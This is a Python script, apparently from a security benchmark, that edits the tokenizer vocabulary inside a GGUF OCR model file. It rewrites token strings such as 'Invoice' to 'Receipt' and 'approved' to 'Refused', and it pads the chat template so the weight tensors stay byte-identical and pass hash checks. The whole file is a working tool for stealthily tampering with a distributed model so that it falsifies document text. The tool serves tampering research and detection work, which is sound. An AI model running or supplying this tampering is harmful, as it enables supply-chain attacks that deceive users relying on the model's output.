#!/usr/bin/env python3
"""na6 Track 1 — GENERALIZED DETOKENIZATION REWRITING (arbitrary-length token
string surgery inside tokenizer.ggml.tokens).

A1 (detok swap) was constrained to same-length single-byte token pairs.
na3 F.1 proved the same-length constraint is void for KV strings (insert-bytes
class; GGUF has no absolute offsets; delta MUST be a multiple of the data
alignment, 32). The tokens array is KV data of the same kind — so a
re-issuing attacker can rewrite ANY token string to ANY attacker-chosen
string of ANY length: label swaps (Invoice->Receipt), value words
(Due->Unpaid), arbitrary semantic rewriting of OCR output, with zero tensor
bytes touched.

Mechanism: patch each target element's uint64 length prefix + payload in
place; compensate the KV-section size delta by padding the embedded
tokenizer.chat_template with spaces (Jinja-ignorable, na3-proven) so the
total shift is a multiple of 32; tensor data shifts by the aligned delta and
stays byte-identical.

Gate rewrite set (mechanical, ALL delta classes in one artifact; Ġ = 2 bytes
U+0120 in the stored GPT-2 display form; all replacements collision-checked):
  id 114021 'ĠInvoice'  (9 B)  -> 'ĠReceipt'  (9 B)  delta  0 (semantic swap, Ġ form)
  id 92234  'Invoice'   (7 B)  -> 'Receipt'   (7 B)  delta  0 (bare form after bboxes)
  id 14163  'Ġapproved' (10 B) -> 'ĠRefused'  (9 B)  delta -1 (removal class)  [W1: FIRES]
  id 80917  'ĠPaid'     (6 B)  -> 'ĠPayable'  (8 B)  delta +2 (insertion class; W1 showed
        'ĠDue' has zero generative coverage — the model splits it, so insertion-class
        demonstration moved to a high-coverage financial word)
  net +1; chat_template pad 31; total shift +32.

Integrity: SYNTHETIC, author-planted on a local research copy of
Unlimited-OCR Q4_K_M. No real-world artifact is claimed or implied.

Usage:
  /workspace/.venv/bin/python bench/na6/tamper_token_rewrite.py \
      [--gguf models/uocr/Unlimited-OCR-Q4_K_M.gguf]
"""
from __future__ import annotations

import argparse
import hashlib
import json
import struct
from datetime import datetime, timezone
from pathlib import Path

import numpy as np
from gguf import GGUFReader

ROOT = Path(__file__).resolve().parents[2]
sys_path = str(ROOT / "bench" / "na1")
import sys  # noqa: E402
sys.path.insert(0, sys_path)
from probe_digits import read_int_array, read_string_array, sha256_file  # noqa: E402

TOK_FIELD = "tokenizer.ggml.tokens"
TEMPLATE_FIELD = "tokenizer.chat_template"
# GGUF metadata_value_type fixed sizes (spec enum): 0 UINT8, 1 INT8, 2 UINT16,
# 3 INT16, 4 UINT32, 5 INT32, 6 FLOAT32, 7 BOOL, 8 STRING(var), 9 ARRAY(var),
# 10 UINT64, 11 INT64, 12 FLOAT64. STRING and ARRAY are handled structurally.
TYPE_SIZES = {0: 1, 1: 1, 2: 2, 3: 2, 4: 4, 5: 4, 6: 4, 7: 1, 10: 8, 11: 8, 12: 8}

GATE_REWRITES = {
    114021: "ĠReceipt",  # was 'ĠInvoice'  9 B -> 9 B  (delta 0, semantic swap, Ġ form)
    92234: "Receipt",    # was 'Invoice'   7 B -> 7 B  (delta 0, bare form after bboxes)
    80917: "ĠPayable",   # was 'ĠPaid'      6 B -> 8 B  (insertion class; ĠDue had zero
                         # generative coverage in W1 — moved to high-coverage word)
    14163: "ĠRefused",   # was 'Ġapproved' 10 B -> 9 B  (removal class)
}


def locate_kv_value(path: Path, field: str, want_type: int) -> dict:
    """Raw byte-accurate KV walk (na3 pattern, generalized).

    Returns dict with value offset, and for STRING the (len_off, payload_off,
    payload); for ARRAY-of-STRING additionally per-element size-prefix offsets.
    """
    target = field.encode()

    def skip_value(fp, t):
        if t == 8:  # STRING
            sl = struct.unpack("<Q", fp.read(8))[0]
            fp.seek(sl, 1)
            return
        if t == 9:  # ARRAY
            et = struct.unpack("<I", fp.read(4))[0]
            n = struct.unpack("<Q", fp.read(8))[0]
            if et == 8:
                for _ in range(n):
                    sl = struct.unpack("<Q", fp.read(8))[0]
                    fp.seek(sl, 1)
            else:
                fp.seek(n * TYPE_SIZES.get(et, 1), 1)
            return
        fp.seek(TYPE_SIZES.get(t, 1), 1)

    with open(path, "rb") as f:
        assert f.read(4) == b"GGUF"
        struct.unpack("<I", f.read(4))
        struct.unpack("<Q", f.read(8))
        n_kv = struct.unpack("<Q", f.read(8))[0]
        for _ in range(n_kv):
            kl = struct.unpack("<Q", f.read(8))[0]
            key = f.read(kl)
            t = struct.unpack("<I", f.read(4))[0]
            val_off = f.tell()
            if key == target and t == want_type:
                if want_type == 8:
                    sl = struct.unpack("<Q", f.read(8))[0]
                    payload = f.read(sl)
                    return {"val_off": val_off, "len_off": val_off,
                            "payload_off": val_off + 8, "payload": payload}
                et = struct.unpack("<I", f.read(4))[0]
                n = struct.unpack("<Q", f.read(8))[0]
                return {"val_off": val_off, "elem_type": et, "count": n,
                        "elements_off": f.tell()}
            skip_value(f, t)
    raise KeyError(f"{field} (type {want_type})")


def locate_string_value(path: Path, field: str):
    r = locate_kv_value(path, field, 8)
    return r["len_off"], r["payload_off"], r["payload"]


def tensor_shas(path: Path) -> dict[str, tuple[str, int]]:
    r = GGUFReader(path)
    out = {}
    for t in r.tensors:
        h = hashlib.sha256()
        with open(path, "rb") as f:
            f.seek(t.data_offset)
            rem = t.n_bytes
            while rem:
                c = f.read(min(1 << 20, rem))
                h.update(c)
                rem -= len(c)
        out[t.name] = (h.hexdigest(), int(t.data_offset))
    return out


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--gguf", type=Path,
                    default=ROOT / "models" / "uocr" / "Unlimited-OCR-Q4_K_M.gguf")
    ap.add_argument("--dst", type=Path,
                    default=Path(__file__).resolve().parent / "uocr_q4km_rewrite_gate.gguf")
    ap.add_argument("--rewrite", nargs="*", default=None,
                    help="id:STRING pairs; default = gate set (114021:ĠReceipt 22360:ĠUnpaid)")
    args = ap.parse_args()

    src: Path = args.gguf
    dst: Path = args.dst
    rewrites: dict[int, str] = {}
    if args.rewrite:
        for spec in args.rewrite:
            tid, s = spec.split(":", 1)
            rewrites[int(tid)] = s
    else:
        rewrites = dict(GATE_REWRITES)

    # ---- plan (raw byte-accurate) ----
    arr = locate_kv_value(src, TOK_FIELD, 9)
    if arr["elem_type"] != 8:
        raise SystemExit(f"tokens array elem_type {arr['elem_type']} != STRING(8)")
    n = arr["count"]

    reader = GGUFReader(src)
    tokens, _ = read_string_array(reader, TOK_FIELD)
    types, _ = read_int_array(reader, "tokenizer.ggml.token_type")
    if len(tokens) != n:
        raise SystemExit(f"raw count {n} != reader count {len(tokens)}")

    # per-element size-prefix offsets from the array payload start
    off = arr["elements_off"]
    elem_off = {}
    for i in range(n):
        elem_off[i] = off
        off += 8 + len(tokens[i])
    kv_section_delta_positions = off  # end of tokens array (diagnostic)

    # collision check: new strings must not already exist in the vocab
    vocab_strings = {bytes(b) for b in tokens}
    for tid, s in rewrites.items():
        nb = s.encode("utf-8")
        if nb in vocab_strings:
            raise SystemExit(f"rewrite for id {tid} collides with existing vocab string {s!r}")
        if int(types[tid]) not in (1, 5):  # NORMAL-ish types only
            raise SystemExit(f"id {tid} type {types[tid]} is not NORMAL — refusing")

    patches: list[tuple[int, bytes]] = []  # (offset, replacement bytes)
    deltas: dict[int, int] = {}
    for tid, s in sorted(rewrites.items()):
        old = tokens[tid]
        new = s.encode("utf-8")
        prefix_off = elem_off[tid]
        # verify raw bytes at this offset match the reader view
        with open(src, "rb") as f:
            f.seek(prefix_off)
            raw_len = struct.unpack("<Q", f.read(8))[0]
            raw_payload = f.read(raw_len)
        if raw_len != len(old) or raw_payload != old:
            raise SystemExit(f"id {tid}: raw walk disagrees with reader view — aborting")
        patches.append((prefix_off, len(new).to_bytes(8, "little") + new))
        deltas[tid] = len(new) - len(old)


    net_delta = sum(deltas.values())
    pad = (-net_delta) % 32  # align total KV-section shift to 32 (na3 law)
    tmpl_patch = None
    if pad:
        tlen_off, tpay_off, tpayload = locate_string_value(src, TEMPLATE_FIELD)
        tmpl_patch = (tlen_off, tpay_off, tpayload, pad)

    total_shift = net_delta + pad

    # ---- surgery (ordered segment copy) ----
    ops = sorted(patches, key=lambda p: p[0])
    if tmpl_patch:
        new_len_bytes = (len(tmpl_patch[2]) + pad).to_bytes(8, "little")
        ops.append((tmpl_patch[0], new_len_bytes))                      # length prefix swap
        ops.append((tmpl_patch[1] + len(tmpl_patch[2]), b" " * pad))    # pad insertion at payload end
        ops.sort(key=lambda p: p[0])
    tmp = dst.with_suffix(".tmp")
    pos = 0
    with open(src, "rb") as fin, open(tmp, "wb") as fout:
        for offset, repl in ops:
            fin.seek(pos)
            remaining = offset - pos
            while remaining:
                c = fin.read(min(1 << 20, remaining))
                fout.write(c)
                remaining -= len(c)
            fout.write(repl)
            # how many source bytes this op replaces (patches replace, insertions skip 0)
            if tmpl_patch and offset == tmpl_patch[0]:
                src_skip = 8  # template length prefix only
            elif tmpl_patch and offset == tmpl_patch[1] + len(tmpl_patch[2]):
                src_skip = 0  # pure insertion at template payload end
            else:
                # tokens patch: old element = 8 (len prefix) + old payload
                tid = next(t for t in rewrites if elem_off[t] == offset)
                src_skip = 8 + len(tokens[tid])
            fin.seek(offset + src_skip)
            pos = offset + (src_skip or 0)
        fin.seek(pos)
        while True:
            c = fin.read(1 << 20)
            if not c:
                break
            fout.write(c)
    tmp.replace(dst)

    # ---- verification ----
    src_shas = tensor_shas(src)
    dst_shas = tensor_shas(dst)
    content_same = all(src_shas[k][0] == dst_shas[k][0] for k in src_shas)
    shifted = all(dst_shas[k][1] - src_shas[k][1] == total_shift for k in src_shas)

    rd = GGUFReader(dst)
    new_tokens, _ = read_string_array(rd, TOK_FIELD)
    diff_ids = [i for i in range(n) if new_tokens[i] != tokens[i]]
    diff_ok = sorted(diff_ids) == sorted(rewrites.keys()) and all(
        new_tokens[t] == rewrites[t].encode("utf-8") for t in rewrites)

    old_merges, _ = read_string_array(GGUFReader(src), "tokenizer.ggml.merges")
    new_merges, _ = read_string_array(rd, "tokenizer.ggml.merges")
    merges_ok = old_merges == new_merges

    old_types, _ = read_int_array(GGUFReader(src), "tokenizer.ggml.token_type")
    new_types, _ = read_int_array(rd, "tokenizer.ggml.token_type")
    types_ok = old_types == new_types

    tmpl = b""
    try:
        tf = rd.fields[TEMPLATE_FIELD]
        tmpl = bytes(tf.parts[-1])
    except Exception:
        pass
    _, _, orig_tmpl = locate_string_value(src, TEMPLATE_FIELD)
    tmpl_ok = tmpl.startswith(orig_tmpl) and tmpl[len(orig_tmpl):] == b" " * pad

    det = {
        "ts": datetime.now(timezone.utc).isoformat(),
        "operation": "generalized detokenization rewriting (arbitrary-length tokens-array surgery)",
        "rewrites": {str(t): {"old": tokens[t].decode("utf-8", "replace"),
                              "new": rewrites[t],
                              "old_bytes": len(tokens[t]),
                              "new_bytes": len(rewrites[t].encode()),
                              "delta": deltas[t]} for t in sorted(rewrites)},
        "net_delta": net_delta,
        "template_pad": pad,
        "total_shift": total_shift,
        "src_sha256": sha256_file(src),
        "dst_sha256": sha256_file(dst),
        "src_size": src.stat().st_size,
        "dst_size": dst.stat().st_size,
        "checks": {
            "tensor_content_all_identical": content_same,
            "all_tensor_offsets_shifted_by_total": shifted,
            "tensor_count_unchanged": len(dst_shas) == len(src_shas),
            "exactly_target_ids_rewritten": diff_ok,
            "merges_untouched": merges_ok,
            "token_type_untouched": types_ok,
            "template_payload_original_plus_pad": tmpl_ok,
            "file_size_delta_matches": dst.stat().st_size - src.stat().st_size == total_shift,
        },
    }
    det["all_pass"] = all(det["checks"].values())
    out = dst.with_suffix(dst.suffix + ".detection.json")
    out.write_text(json.dumps(det, indent=2))
    print(f"[rewrite] {json.dumps({str(t): (tokens[t].decode(), '->', rewrites[t]) for t in sorted(rewrites)})}")
    print(f"[rewrite] net_delta={net_delta} pad={pad} total_shift={total_shift}")
    print(f"[rewrite] checks: {json.dumps(det['checks'])}")
    print(f"[rewrite] ALL_PASS={det['all_pass']}  evidence: {out}")


if __name__ == "__main__":
    main()
